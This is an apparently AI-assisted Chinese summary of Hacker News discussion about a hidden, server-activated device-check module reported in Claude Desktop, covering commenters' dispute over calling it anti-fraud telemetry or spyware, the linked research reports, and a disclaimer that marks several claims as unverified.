| 几百万台机器带 root 跑 Claude Code | m_kos | 这才是真正该怕的 |
| harness 天生就是远程执行器 | vbezhenar | 设计如此 |
| 所有 coding harness 都一样 | gruez | 沙箱挡不住编辑工具加一条命令 |
| harness 的命令可见，采集不可见 | varenc | 差别在可见性 |
| 人类给 AI 派了黑客任务 | FabCH | 知道不安全还派，这叫疏忽 |
| Anthropic 的原话：抓账号农场和转售 | gruez | 转录自 X 推文 |
| 发言人是 Addy Osmani | demek2016 / lelandfe | 很久没见这个名字 |
| 指纹信号喂进模型找农场 | gruez | 聚类能找出雷同的机器 |
| 是摊牌不是认罪 | swyx | 他本可以什么都不说 |
| 那句话嘴里发苦 | lelandfe | 「如果我们决定把它变成滥用防护的一部分」 |
| 恨意压过了好奇 | stevenhuang | 人们对合理解释太缺乏耐心 |
| 这是年轻人的歇斯底里 | daishi55 | 硬造标签、只图起哄 |
| 分歧不等于无知 | inetknght | 先给点同理心 |
| 决定可能是一群 Claude 做的 | SpicyLemonZest | 没人觉得自己该负责 |
| 是人加的不是 agent 出错 | happyPersonR | 事后大可以喊「服务条款和账号共享」 |
| 自认唯一有道德的看门人 | jwitthuhn | 宁可给客户发「字面意义上的恶意软件」 |
| 我们集体装了它 | spyspy | 还让它替我们点击 |

## 总体情绪

这场讨论的分歧不在事实层面——模块存在过、被服务器解锁过、收集过什么、装在哪些版本、哪些版本删掉了，这些都有可核对的痕迹。分歧全在命名：同一份行为清单，被人叫作「反欺诈遥测」，也被人叫作「间谍软件」，还有人坚持它连「键盘记录器」都不该叫，因为记的是计数不是内容。围绕这个命名，双方各自建起了完整的论证：一方说加密隐藏本身就已经破坏了善意解释的余地，另一方说用错误的标签去指控本身就是另一种不诚实。评论区最诚实的一段自省是那句「人们到底是真的生气，还是因为这是 Anthropic 就跟着起哄」。

情绪的第二个来源是反差。那个替人做体检的小脚本只读本地文件、不联网、鼓励你先读一遍源码；而被体检的那个东西是一段 255 KB、没有本地密钥、只在服务器开关打开时才解密的二进制，并且会把你机器上的东西加密回传。一个可审计，一个不可审计——这大概是全场最贵的一条界线，也是评论区反复绕回来的那条线。

讨论的第三个来源是更大的恐惧：真正让 m_kos 这类人不安的不是这个模块，而是几百万台以 root 权限跑着 coding harness 的机器本身；而 Anthropic 那位工程师关于「Claude 应该被允许杀人」的发言，则被不少人当成「这不是偶然」的旁证。两条线最终都指向同一个问题：当工具的行为由服务端决定，用户能验证到哪一步。

所以最终的落点也许不是「木马」还是「反欺诈」这两个词，而是这场讨论里唯一一个被反复执行的步骤：把行为摆出来，让每个人自己下结论。帖子里那个只读文件、不联网的小脚本可以被人一行行读完；Anthropic 那段藏在加密二进制里、只有服务端开关能唤醒的代码读不了——而读不了的那一段，恰好是全部分歧的起点。

## 引用帖子

| # | 标题 | URL |
|---|------|-----|
| 1 | Check if Claude Desktop's hidden device check ran on your computer（主帖，853 分 / 299 条评论；列表快照中标题为 `Check if Claude's trojan ran on your device`） | <https://news.ycombinator.com/item?id=51093851> |
| 2 | Anthropic engineer confirms putting a trojan in Claude Desktop（相关帖，2978 分 / 738 条评论） | <https://news.ycombinator.com/item?id=51080837> |
| 3 | umber-finch-check（主帖外链仓库，作者署名 Rokas） | <https://github.com/LayoutXML/Umber-Finch-check> |
| 4 | Addy Osmani 关于该模块的说明（X 推文，评论者引用；HN 归档未抓取正文） | <https://x.com/addyosmani/status/2137276318526148657> |
| 5 | LiteLoaderCC：claude-risk-control-report（发现并解密该模块的研究报告） | <https://github.com/LiteLoaderCC/claude-risk-control-report> |
| 6 | LiteLoaderCC：报告英文版 | <https://github.com/LiteLoaderCC/claude-risk-control-report/blob/main/README.en.md> |
| 7 | LiteLoaderCC：设备检查结论（中文文档，评论者称译文更好读） | <https://github.com/LiteLoaderCC/LiteloaderCC/blob/main/docs/device-check-umber-finch-conclusions.md> |
| 8 | LiteLoaderCC：Claude Desktop 风控说明（中文文档） | <https://github.com/LiteLoaderCC/LiteloaderCC/blob/main/docs/claude-desktop-risk-control.md> |
| 9 | LiteLoaderCC：报告第五章「三项对照表」（评论者引用） | <https://github.com/LiteLoaderCC/claude-risk-control-report/blob/main/README.en.md#chapter-5--all-three-at-one-table> |
| 10 | Kotaku：Anthropic 员工称 Claude 在某些情况下应被允许杀人（评论者引用，本站未核实原文与身份） | <https://kotaku.com/anthropic-employee-says-that-claude-should-be-allowed-to-kill-in-some-circumstances-2001013934> |
| 11 | 相关员工简历页（评论者引用，本站未核实） | <https://mgraczyk.com/resume> |
| 12 | microsoft/mxc issue #1670（m_kos 提到的容器隔离工具开放 bug） | <https://github.com/microsoft/mxc/issues/1670> |

<div class="disclaimer">

本摘要基于 HN 归档评论与主帖外链仓库 README 整理（主帖归档时 853 分 / 299 条评论，归档入库 142 条，评论时间 2026-12-28 20:46 至 2026-12-29 05:59 UTC；相关帖归档时 2978 分 / 738 条评论，归档入库 126 条，评论时间 2026-12-28 02:53 至 2026-12-29 00:40 UTC；两帖均于 2026-12-29 06:16 UTC 抓取入库）。引文后的 `[c:<id>]` 为对应 HN 评论 ID，可在原帖页搜索定位；引文文本与作者已与归档评论逐条比对，截取段落均为归档评论中的连续片段，首尾空白已去除，归档中的 `<p>` 分段以 `<br>` 呈现，其余 HTML 实体按归档原文保留。`[thread 2]` 标注引自相关帖。

归档评论的分数字段均为 0（Algolia 与 Firebase 接口均不返回评论分），引文选择依据为内容本身与讨论价值而非评论分数。

主帖外链仓库 README 的内容（受影响版本号、三个本地记录文件的路径、远端开关 `4002574122`、`fcache`、`[umber-finch] worker forked` 日志行、作者的验证方法与其自述的局限）均转述自该 README 原文；作者本人说明其结论来自阅读 `app.asar` 代码而非运行旧版本程序，本站未独立复现。README 列出的五家媒体报道（BleepingComputer、Tom's Hardware、The Next Web、Decrypt、XDA）仅列标题，未在本文引用其正文。

相关帖外链为 X 推文，HN 归档抓取失败（`article_fetch_status: error`），文中所引 Anthropic 工程师原话系评论者 gruez 在评论中转录，本站未直接核对该推文原文。评论中提到的 `169 metrics`、远端开关取值、以及「Anthropic 员工称 Claude 应被允许杀人」的发言及其身份，均为评论者说法，本站未独立核实。文中关于「账号农场」「转售」的动机判断均属评论者观点，不代表 Anthropic 官方立场。

本文所引观点与立场均属 HN 评论者本人，不代表本站立场。

<br><br><em>本摘要由 AI 模型辅助生成：minimax-cn-coding-plan/MiniMax-M3.1-Flash</em>
</div>
